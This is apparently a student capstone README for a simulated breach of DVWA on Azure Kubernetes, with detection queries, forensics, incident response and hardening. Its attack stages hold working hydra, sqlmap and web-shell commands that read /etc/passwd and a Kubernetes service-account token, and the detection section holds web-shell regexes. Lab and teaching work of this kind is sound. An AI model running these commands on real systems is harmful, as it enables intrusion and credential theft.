# Cryvion Networks — End-to-End Breach Lifecycle Simulation in Containerized Environments

> **Academic Capstone Project · 6th Semester · Cybersecurity Engineering**  
> A fully simulated enterprise breach lifecycle built on Microsoft Azure — from initial reconnaissance to forensic investigation, incident response, and hardened re-architecture.

---

## Table of Contents

- [Overview](#overview)
- [Project Context](#project-context)
- [Architecture](#architecture)
- [Tech Stack](#tech-stack)
- [Prerequisites](#prerequisites)
- [Repository Structure](#repository-structure)
- [Getting Started](#getting-started)
  - [1. Clone & Configure](#1-clone--configure)
  - [2. Provision Azure Infrastructure](#2-provision-azure-infrastructure)
  - [3. Deploy the Target Environment](#3-deploy-the-target-environment)
  - [4. Set Up the SIEM](#4-set-up-the-siem)
  - [5. Deploy the Attacker Machine](#5-deploy-the-attacker-machine)
- [Attack Simulation](#attack-simulation)
  - [Stage 1 — Reconnaissance](#stage-1--reconnaissance)
  - [Stage 2 — Credential Brute Force](#stage-2--credential-brute-force)
  - [Stage 3 — SQL Injection & Data Exfiltration](#stage-3--sql-injection--data-exfiltration)
  - [Stage 4 — Web Shell & Persistence](#stage-4--web-shell--persistence)
  - [Stage 5 — Lateral Movement](#stage-5--lateral-movement)
- [Detection & Monitoring](#detection--monitoring)
- [Forensic Investigation](#forensic-investigation)
- [Incident Response](#incident-response)
- [Security Hardening](#security-hardening)
- [MITRE ATT&CK Mapping](#mitre-attck-mapping)
- [Cyber Kill Chain](#cyber-kill-chain)
- [Key Metrics](#key-metrics)
- [Disclaimer](#disclaimer)
- [License](#license)

---

## Overview

This project simulates an end-to-end breach lifecycle against a fictional enterprise — **Cryvion Networks** — running containerized workloads on **Azure Kubernetes Service (AKS)**. It covers every phase of a real-world multi-stage cyberattack and maps each action to the [MITRE ATT&CK Enterprise framework](https://attack.mitre.org/) and the [Lockheed Martin Cyber Kill Chain](https://www.lockheedmartin.com/en-us/capabilities/cyber/cyber-kill-chain.html).

The simulation is structured around five practitioner roles:

| Role | Responsibility |
|---|---|
| SOC Analyst | Monitors Sentinel dashboards, triages alerts |
| Incident Responder | Executes containment and eradication steps |
| Threat Hunter | Writes KQL queries to surface attacker TTPs |
| DevSecOps Engineer | Hardens the CI/CD pipeline post-breach |
| Security Architect | Re-designs infrastructure on Zero Trust principles |

The goal is not just to simulate an attack but to build the full operational loop: **detect → investigate → contain → harden**.

---

## Project Context

```
Company         : Cryvion Networks (fictional)
Project Title   : Design and Evaluation of an End-to-End Breach
                  Lifecycle Simulation in Containerized Environments
Semester        : 6th Semester — Minor Project
Frameworks      : MITRE ATT&CK Enterprise | Cyber Kill Chain | NIST CSF
Cloud Platform  : Microsoft Azure (Student Subscription)
Performed By    : Anuj Priyadarshi
```

---

## Architecture

```
┌─────────────────────────────────────────────────────────────────────┐
│                        Azure Subscription                           │
│                    Resource Group: cryvion-breach-lab               │
│                                                                     │
│   ┌──────────────────────────────┐   ┌─────────────────────────┐    │
│   │      cryvion-vnet (VNet)     │   │   Microsoft Sentinel    │    │
│   │      10.0.0.0/16             │   │   + Log Analytics WS    │    │
│   │                              │   │   + Defender Containers │    │
│   │  ┌─────────────────────┐     │   └─────────────────────────┘    │
│   │  │  aks-subnet         │     │              ▲                   │
│   │  │  10.0.1.0/24        │     │              │ Logs              │
│   │  │                     │     │              │                   │   
│   │  │  ┌───────────────┐  │     │   ┌──────────────────────┐       │
│   │  │  │  AKS Cluster  │──┼─────┼──►│  Azure Key Vault     │       │
│   │  │  │  (cryvion-aks)│  │     │   │  (Secrets Manager)   │       │
│   │  │  │               │  │     │   └──────────────────────┘       │
│   │  │  │  ┌─────────┐  │  │     │                                  │
│   │  │  │  │  DVWA   │  │  │     │   ┌──────────────────────┐       │
│   │  │  │  │  Pod    │  │  │     │   │  Azure Container     │       │
│   │  │  │  │ (Target)│  │  │     │   │  Registry (ACR)      │       │
│   │  │  │  └─────────┘  │  │     │   └──────────────────────┘       │
│   │  │  └───────────────┘  │     │                                  │
│   │  └─────────────────────┘     │                                  │
│   │                              │                                  │
│   │  ┌─────────────────────┐     │                                  │
│   │  │  attacker-subnet    │     │                                  │
│   │  │  10.0.2.0/24        │     │                                  │
│   │  │                     │     │                                  │
│   │  │  ┌───────────────┐  │     │                                  │
│   │  │  │  Attacker VM  │  │     │                                  │
│   │  │  │  (Kali/Ubuntu)│  │     │                                  │
│   │  │  └───────────────┘  │     │                                  │
│   │  └─────────────────────┘     │                                  │
│   └──────────────────────────────┘                                  │
└─────────────────────────────────────────────────────────────────────┘
```

---

## Tech Stack

| Category | Technology |
|---|---|
| Cloud Platform | Microsoft Azure (Student Subscription) |
| Container Orchestration | Azure Kubernetes Service (AKS) |
| Target Application | DVWA (Damn Vulnerable Web Application) |
| SIEM | Microsoft Sentinel + Log Analytics Workspace |
| Threat Detection | Microsoft Defender for Containers |
| Secrets Management | Azure Key Vault |
| Container Registry | Azure Container Registry (ACR) |
| Image Scanning | Trivy (open source) |
| WAF | Azure Application Gateway WAF v2 |
| Attack Tools | nmap, hydra, sqlmap, nikto, gobuster, netcat, metasploit |
| Query Language | KQL (Kusto Query Language) |
| IaC / CLI | Azure CLI (`az`) |
| Container Runtime | Docker |
| Orchestration CLI | kubectl |

---

## Prerequisites

Before you start, ensure the following are in place on your local machine.

**Accounts & Access**

- Microsoft Azure account with an active Student Subscription
- Azure CLI installed and authenticated (`az login`)
- Git installed

**Local Tools**

```bash
# Verify each tool is installed and on your PATH
az --version          # Azure CLI >= 2.50.0
docker --version      # Docker >= 24.x
kubectl version       # kubectl >= 1.27
git --version         # Git >= 2.x
```

**Installation links** (if any are missing):

- [Azure CLI](https://learn.microsoft.com/en-us/cli/azure/install-azure-cli)
- [Docker Desktop](https://www.docker.com/products/docker-desktop)
- [kubectl](https://kubernetes.io/docs/tasks/tools/)
- [Git](https://git-scm.com/downloads)

---

## Repository Structure

```
cryvion-networks-breach-sim/
│
├── README.md                          ← You are here
│
├── infrastructure/
│   ├── vnet.sh                        ← Azure VNet + subnet provisioning
│   ├── aks-cluster.sh                 ← AKS cluster creation
│   ├── sentinel-setup.sh             ← Log Analytics + Sentinel setup
│   └── attacker-vm.sh                ← Attacker VM provisioning
│
├── kubernetes/
│   ├── dvwa-deployment.yaml           ← DVWA target app deployment
│   ├── network-policy-default-deny.yaml   ← Zero Trust baseline
│   ├── network-policy-allow-web-db.yaml   ← Explicit allow rules
│   ├── pod-security-policy.yaml       ← Non-root, read-only filesystem
│   └── isolation-policy.yaml         ← Emergency quarantine policy
│
├── attack-simulation/
│   ├── 01-recon.sh                    ← nmap + nikto reconnaissance
│   ├── 02-bruteforce.sh               ← hydra credential attack
│   ├── 03-sqli.sh                     ← sqlmap injection + exfiltration
│   ├── 04-webshell/
│   │   └── shell.php                  ← PHP web shell (lab use only)
│   └── 05-lateral-movement.sh        ← K8s API enumeration
│
├── detection/
│   ├── kql-queries/
│   │   ├── brute-force-detection.kql
│   │   ├── sqli-detection.kql
│   │   ├── webshell-detection.kql
│   │   ├── lateral-movement-detection.kql
│   │   └── full-attack-timeline.kql
│   └── sentinel-analytics-rules.json ← Exportable Sentinel rules
│
├── forensics/
│   ├── collect-evidence.sh            ← Container forensic artifact collection
│   ├── attack-timeline-query.kql      ← Timeline reconstruction query
│   └── mitre-attack-mapping.md        ← Full technique mapping reference
│
├── incident-response/
│   ├── containment.sh                 ← Network isolation + NSG block
│   ├── eradication.sh                 ← Remove artifacts, rebuild pod
│   └── recovery-verification.sh      ← Post-recovery health check
│
├── hardening/
│   ├── zero-trust-policies.yaml       ← Production-grade NetworkPolicies
│   ├── key-vault-setup.sh             ← Key Vault + CSI driver config
│   ├── waf-setup.sh                   ← Application Gateway WAF v2
│   ├── pod-security-hardening.yaml    ← Hardened PodSecurityPolicy
│   └── trivy-pipeline.yaml            ← DevSecOps CI/CD scan config
│
├── reports/
│   ├── executive-incident-report.md   ← Final executive report template
│   └── nist-csf-mapping.md            ← NIST CSF controls mapping
│
└── cleanup/
    └── destroy-all.sh                 ← Delete all Azure resources
```

---

## Getting Started

### 1. Clone & Configure

```bash
git clone https://github.com/itsmeanuj311/breach-lifecycle-simulation-in-containarized-enviroments.git
cd breach-lifecycle-simulation-in-containarized-enviroments
```

Set your Azure subscription:

```bash
az login
az account set --subscription "YOUR_SUBSCRIPTION_ID"

# Confirm the active subscription
az account show --query "{Name:name, ID:id, State:state}" --output table
```

### 2. Provision Azure Infrastructure

```bash
# Create the resource group that holds everything
az group create \
  --name Cryvion-Networks \
  --location centralindia \
  --tags project=cryvion-networks environment=lab

# Provision the Virtual Network and subnets
bash infrastructure/vnet.sh

# Create the AKS cluster (takes ~8 minutes)
bash infrastructure/aks-cluster.sh

# Connect kubectl to the new cluster
az aks get-credentials \
  --resource-group Cryvion-Networks \
  --name Cryvion-aks

# Verify nodes are ready
kubectl get nodes
```

### 3. Deploy the Target Environment

```bash
# Create the application namespace
kubectl create namespace cryvion-app

# Deploy DVWA (the vulnerable target application)
kubectl apply -f kubernetes/dvwa-deployment.yaml

# Wait for the external IP to be assigned (2-3 minutes)
kubectl get service dvwa-service -n cryvion-app --watch
```

Once the `EXTERNAL-IP` column populates, open `http://<EXTERNAL-IP>/dvwa` in your browser. Default credentials: `admin` / `password`.

> **Important:** Before running any attack simulation, set DVWA security to **Low** via the Security page inside the application.

### 4. Set Up the SIEM

```bash
# Create the Log Analytics Workspace
bash infrastructure/sentinel-setup.sh

# Enable AKS diagnostic logging to Sentinel
az aks enable-addons \
  --resource-group Cryvion-Networks \
  --name Cryvion-aks \
  --addons monitoring \
  --workspace-resource-id $(az monitor log-analytics workspace show \
    --resource-group Cryvion-Networks \
    --workspace-name Cryvion-sentinel-ws \
    --query id -o tsv)

# Enable Microsoft Defender for Containers
az security pricing create --name Containers --tier Standard
```

Then in the Azure Portal: search **Microsoft Sentinel** → **+ Add** → select `cryvion-sentinel-ws` → **Add Microsoft Sentinel**.

Load the pre-built analytics rules:

```bash
# Import KQL detection rules into Sentinel
# (Do this from Sentinel → Analytics → Import)
# File: detection/sentinel-analytics-rules.json
```

### 5. Deploy the Attacker Machine

```bash
# Provision the attacker VM in the isolated subnet
bash infrastructure/attacker-vm.sh

# SSH into the VM (get the public IP from portal or the script output)
ssh attackeruser@<ATTACKER_VM_PUBLIC_IP>

# Once inside, install the penetration testing toolkit
sudo apt update && sudo apt install -y \
  nmap nikto gobuster sqlmap hydra netcat john \
  curl wget python3 wireshark
```

---

## Attack Simulation

> **Scope statement:** All attack commands in this section are to be executed **only** against resources you own within the `cryvion-breach-lab` resource group. Never run these tools against systems you do not have explicit written permission to test.

Set the target IP as an environment variable before running any stage:

```bash
export TARGET_IP="<DVWA_EXTERNAL_IP>"
```

---

### Stage 1 — Reconnaissance

```bash
# Host discovery
nmap -sn $TARGET_IP

# Service and version enumeration
nmap -sV -sC $TARGET_IP -oN results/recon_scan.txt

# Web application vulnerability scan
nikto -h http://$TARGET_IP -output results/nikto_report.txt

# Directory enumeration
gobuster dir \
  -u http://$TARGET_IP/dvwa \
  -w /usr/share/wordlists/dirb/common.txt \
  -o results/gobuster_results.txt
```

**MITRE ATT&CK:** `T1595.001` (Active Scanning: IP Blocks), `T1595.002` (Vulnerability Scanning)

---

### Stage 2 — Credential Brute Force

```bash
# Brute force the DVWA login form
hydra -l admin \
  -P /usr/share/wordlists/rockyou.txt \
  $TARGET_IP \
  http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" \
  -V -t 4 \
  -o results/hydra_results.txt
```

**MITRE ATT&CK:** `T1110.001` (Brute Force: Password Guessing), `T1078` (Valid Accounts)

---

### Stage 3 — SQL Injection & Data Exfiltration

After a successful login, retrieve your session cookie from the browser's DevTools (Application → Cookies → `PHPSESSID`).

```bash
export COOKIE="PHPSESSID=<YOUR_SESSION_ID>; security=low"

# Enumerate databases
sqlmap -u "http://$TARGET_IP/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="$COOKIE" \
  --dbs --batch \
  --output-dir=results/sqlmap

# Extract tables from the dvwa database
sqlmap -u "http://$TARGET_IP/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="$COOKIE" \
  -D dvwa --tables --batch

# Dump the users table (simulated PII exfiltration)
sqlmap -u "http://$TARGET_IP/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="$COOKIE" \
  -D dvwa -T users --dump --batch
```

**MITRE ATT&CK:** `T1190` (Exploit Public-Facing Application), `T1005` (Data from Local System), `T1041` (Exfiltration Over C2 Channel)

---

### Stage 4 — Web Shell & Persistence

```bash
# Upload the web shell via DVWA's File Upload page
# The shell is located at: attack-simulation/04-webshell/shell.php

# Verify remote code execution
curl "http://$TARGET_IP/dvwa/hackable/uploads/shell.php?cmd=id"
curl "http://$TARGET_IP/dvwa/hackable/uploads/shell.php?cmd=hostname"
curl "http://$TARGET_IP/dvwa/hackable/uploads/shell.php?cmd=cat+/etc/passwd"

# Confirm container context (not bare-metal host)
curl "http://$TARGET_IP/dvwa/hackable/uploads/shell.php?cmd=cat+/proc/1/cgroup"
```

**MITRE ATT&CK:** `T1505.003` (Server Software Component: Web Shell), `T1059.004` (Command and Scripting Interpreter: Unix Shell)

---

### Stage 5 — Lateral Movement

```bash
# Enumerate environment variables (discover internal services)
curl "http://$TARGET_IP/dvwa/hackable/uploads/shell.php?cmd=env"

# Harvest the Kubernetes service account token
curl "http://$TARGET_IP/dvwa/hackable/uploads/shell.php?cmd=cat+/var/run/secrets/kubernetes.io/serviceaccount/token"

# Probe the Kubernetes API server using the harvested token
curl "http://$TARGET_IP/dvwa/hackable/uploads/shell.php?cmd=curl+-sk+https://kubernetes.default.svc/api/v1/namespaces"

# Internal network scan via the compromised container
curl "http://$TARGET_IP/dvwa/hackable/uploads/shell.php?cmd=nmap+-sn+10.0.1.0/24"
```

**MITRE ATT&CK:** `T1613` (Container and Resource Discovery), `T1550` (Use Alternate Authentication Material), `T1021` (Remote Services), `T1611` (Escape to Host)

---

## Detection & Monitoring

All KQL queries are available in `detection/kql-queries/`. Run them in **Microsoft Sentinel → Logs**.

**Brute Force Detection**

```kql
ContainerLog
| where LogEntry contains "Invalid password" or LogEntry contains "login failed"
| summarize FailedAttempts = count() by bin(TimeGenerated, 5m), ContainerID
| where FailedAttempts > 5
| order by FailedAttempts desc
```

**SQL Injection Detection**

```kql
AzureDiagnostics
| where requestUri_s matches regex @"('|--|;|UNION|SELECT|DROP|1=1)"
| project TimeGenerated, clientIp_s, requestUri_s, httpStatusCode_d
| order by TimeGenerated desc
```

**Web Shell Execution Detection**

```kql
ContainerLog
| where LogEntry matches regex @"cmd=.+(id|whoami|cat|ls|uname|netstat|curl)"
| project TimeGenerated, ContainerID, LogEntry
| order by TimeGenerated desc
```

**Full Attack Timeline Reconstruction**

```kql
union ContainerLog, AzureDiagnostics
| where TimeGenerated > ago(24h)
| extend Stage = case(
    LogEntry contains "Invalid password",         "2 - Brute Force",
    requestUri_s contains "' OR",                 "3 - SQL Injection",
    LogEntry matches regex @"cmd=\w+",            "4 - Web Shell",
    LogEntry contains "kubernetes.default",       "5 - Lateral Movement",
    "1 - Reconnaissance")
| project TimeGenerated, Stage, Detail = coalesce(LogEntry, requestUri_s)
| order by TimeGenerated asc
```

**Sentinel Analytics Rules** — load `detection/sentinel-analytics-rules.json` into Sentinel (Analytics → Import) to create automated, real-time alert rules for all five attack stages.

---

## Forensic Investigation

```bash
# Identify the compromised pod name
kubectl get pods -n cryvion-app

export POD_NAME=$(kubectl get pod -n cryvion-app \
  -l app=dvwa \
  -o jsonpath='{.items[0].metadata.name}')

# Preserve container logs (do this before any remediation)
kubectl logs $POD_NAME -n cryvion-app > forensics/evidence/container_logs.txt
kubectl logs $POD_NAME -n cryvion-app --previous >> forensics/evidence/container_logs_previous.txt

# Inventory recently modified files
kubectl exec -n cryvion-app $POD_NAME -- \
  find / -newer /tmp -type f 2>/dev/null > forensics/evidence/modified_files.txt

# Capture running processes
kubectl exec -n cryvion-app $POD_NAME -- \
  ps aux > forensics/evidence/process_list.txt

# Capture active network connections
kubectl exec -n cryvion-app $POD_NAME -- \
  netstat -tlnp 2>/dev/null > forensics/evidence/network_connections.txt

# Generate MD5 hashes for all evidence files (chain of custody)
md5sum forensics/evidence/* > forensics/evidence/CHECKSUMS.md5
```

Export the attack timeline from Sentinel Logs (using `detection/kql-queries/full-attack-timeline.kql`) and save the output as `forensics/evidence/attack_timeline.csv`.

---

## Incident Response

### Containment

```bash
# Quarantine the compromised pod (deny all ingress + egress)
kubectl apply -f incident-response/isolation-policy.yaml

# Block the attacker's source IP at the network layer
export ATTACKER_IP="<ATTACKER_VM_PUBLIC_IP>"

az network nsg rule create \
  --resource-group cryvion-breach-lab \
  --nsg-name cryvion-aks-nsg \
  --name BlockAttacker \
  --priority 100 \
  --direction Inbound \
  --access Deny \
  --source-address-prefixes $ATTACKER_IP \
  --destination-port-ranges '*'
```

### Eradication

```bash
# Remove the webshell
kubectl exec -n cryvion-app $POD_NAME -- \
  rm /var/www/html/dvwa/hackable/uploads/shell.php

# Force a clean pod rebuild (Kubernetes pulls a fresh image)
kubectl delete pod $POD_NAME -n cryvion-app

# Rotate compromised credentials
kubectl delete secret dvwa-secrets -n cryvion-app 2>/dev/null || true

kubectl create secret generic dvwa-secrets \
  --from-literal=MYSQL_ROOT_PASSWORD="$(openssl rand -base64 24)" \
  --from-literal=DVWA_ADMIN_PASSWORD="$(openssl rand -base64 24)" \
  -n cryvion-app
```

### Recovery Verification

```bash
# Confirm the pod is healthy and running a fresh image
kubectl get pods -n cryvion-app
kubectl describe pod -n cryvion-app -l app=dvwa | grep "Image:"

# Verify the webshell is gone (expect HTTP 404)
curl -o /dev/null -s -w "%{http_code}" \
  "http://$TARGET_IP/dvwa/hackable/uploads/shell.php?cmd=id"

# Remove the quarantine policy now that the system is clean
kubectl delete networkpolicy isolate-compromised-pod -n cryvion-app

echo "Recovery complete. System restored and post-incident monitoring active."
```

---

## Security Hardening

### Zero Trust Network Policies

```bash
kubectl apply -f hardening/zero-trust-policies.yaml
```

This enforces a default-deny posture across all pods in `cryvion-app`. Only explicitly defined communication paths (web → database on port 3306; ingress on ports 80/443) are permitted. Lateral movement between pods becomes impossible by default.

### Secrets Management

```bash
bash hardening/key-vault-setup.sh
```

Moves all credentials out of Kubernetes YAML manifests and into Azure Key Vault. Secrets are injected into pods at runtime via the [Secrets Store CSI Driver](https://secrets-store-csi-driver.sigs.k8s.io/). No passwords ever touch source control.

### Web Application Firewall

```bash
bash hardening/waf-setup.sh
```

Deploys Azure Application Gateway WAF v2 in **Prevention** mode with OWASP CRS 3.2. This ruleset blocks SQL injection patterns, path traversal, and known web scanner signatures (sqlmap, nikto) before requests reach the cluster.

### DevSecOps — Image Scanning in CI/CD

```bash
# Run Trivy manually against the DVWA image
docker run --rm aquasec/trivy:latest image \
  vulnerables/web-dvwa:latest \
  --severity HIGH,CRITICAL \
  --exit-code 1
```

The `hardening/trivy-pipeline.yaml` file integrates this scan into an Azure DevOps pipeline. Images with HIGH or CRITICAL CVEs are blocked from being pushed to ACR and will never reach the cluster.

### Hardened Pod Security

```bash
kubectl apply -f hardening/pod-security-hardening.yaml
```

Key controls enforced:

- `runAsNonRoot: true` — containers cannot run as UID 0
- `readOnlyRootFilesystem: true` — web shell cannot persist to disk
- `allowPrivilegeEscalation: false` — no `sudo` or capability escalation
- `allowedCapabilities: []` — all Linux capabilities dropped

---

## MITRE ATT&CK Mapping

| # | Tactic | Technique ID | Technique Name | Tool Used |
|---|---|---|---|---|
| 1 | TA0043 Reconnaissance | T1595.001 | Active Scanning: IP Blocks | nmap |
| 2 | TA0043 Reconnaissance | T1595.002 | Vulnerability Scanning | nikto |
| 3 | TA0001 Initial Access | T1190 | Exploit Public-Facing App | DVWA / sqlmap |
| 4 | TA0001 Initial Access | T1078 | Valid Accounts | hydra |
| 5 | TA0002 Execution | T1059.004 | Unix Shell | web shell |
| 6 | TA0002 Execution | T1203 | Exploitation for Code Execution | DVWA upload |
| 7 | TA0003 Persistence | T1505.003 | Web Shell | shell.php |
| 8 | TA0004 Privilege Escalation | T1611 | Escape to Host | K8s API |
| 9 | TA0004 Privilege Escalation | T1548 | Abuse Elevation Control | service account |
| 10 | TA0006 Credential Access | T1110.001 | Brute Force: Password Guessing | hydra |
| 11 | TA0006 Credential Access | T1555 | Credentials from Stores | K8s secret token |
| 12 | TA0007 Discovery | T1046 | Network Service Scanning | nmap (via shell) |
| 13 | TA0007 Discovery | T1613 | Container and Resource Discovery | kubectl API |
| 14 | TA0008 Lateral Movement | T1021 | Remote Services | K8s API server |
| 15 | TA0008 Lateral Movement | T1550 | Alternate Authentication Material | SA token |
| 16 | TA0009 Collection | T1005 | Data from Local System | sqlmap DB dump |
| 17 | TA0010 Exfiltration | T1041 | Exfiltration Over C2 Channel | sqlmap HTTP |
| 18 | TA0040 Impact | T1565 | Data Manipulation | user table dump |

Generate the ATT&CK Navigator heatmap at [mitre-attack.github.io/attack-navigator](https://mitre-attack.github.io/attack-navigator/) using the technique IDs above.

---

## Cyber Kill Chain

| Phase | Action | Tool |
|---|---|---|
| 1. Reconnaissance | Port + service scan, web vulnerability scan | nmap, nikto, gobuster |
| 2. Weaponization | PHP web shell crafted; sqlmap payload prepared | Custom + sqlmap |
| 3. Delivery | Web shell uploaded via DVWA file upload; SQLi via URL parameter | Browser, curl |
| 4. Exploitation | DVWA SQLi and file upload vulnerabilities triggered | sqlmap, DVWA |
| 5. Installation | Web shell persisted at `/dvwa/hackable/uploads/shell.php` | HTTP POST |
| 6. Command & Control | HTTP C2 via `?cmd=` parameter; sqlmap maintains DB access | curl, sqlmap |
| 7. Actions on Objectives | User table dumped; K8s API enumerated; internal network scanned | sqlmap, curl |

---

## Key Metrics

Document these values during and after your simulation run. They form the core of your executive incident report.

| Metric | Description | Target |
|---|---|---|
| MTTD | Mean Time to Detect — gap between attack start and first Sentinel alert | < 10 min |
| MTTR | Mean Time to Respond — gap between alert and containment action | < 20 min |
| MTTRec | Mean Time to Recover — gap between containment and clean system | < 30 min |
| Detection Coverage | Percentage of attack stages that triggered a Sentinel alert | ≥ 80% |
| Records Exfiltrated | Number of database rows dumped by sqlmap | Documented |
| CVEs Discovered | Number of HIGH/CRITICAL CVEs in DVWA image via Trivy | Documented |

---

## Cleanup

Run this **after your project is submitted** to stop all Azure charges.

```bash
# Export any final evidence before deletion
kubectl logs -n cryvion-app --all-containers=true > final_export.txt

# Delete the entire resource group and all resources inside it
az group delete \
  --name cryvion-breach-lab \
  --yes \
  --no-wait

echo "All Cryvion Networks lab resources scheduled for deletion."
```

Alternatively, use the cleanup script:

```bash
bash cleanup/destroy-all.sh
```

---

## Disclaimer

> This project is developed exclusively for academic and educational purposes as part of a supervised university capstone curriculum. All attack simulations are performed in a **self-owned, isolated lab environment** on Azure infrastructure provisioned and controlled by the project team.
>
> No real systems, organizations, or networks were targeted at any point. All tools used (nmap, hydra, sqlmap, nikto, metasploit) are legitimate, industry-standard security research tools used daily by professional penetration testers and red teams. Their use in this project strictly follows the scope defined above.
>
> Applying any technique demonstrated here against systems you do not own or do not have **explicit written permission** to test is illegal under the Computer Fraud and Abuse Act (CFAA), the Information Technology Act, and equivalent legislation in your jurisdiction. The authors accept no liability for misuse.

---

## License

This project is submitted as an academic deliverable. Code and documentation may be reused for learning purposes with proper attribution. No warranty is provided.

---

*Cryvion Networks — Breach Lifecycle Simulation · Academic Project · 6th Semester*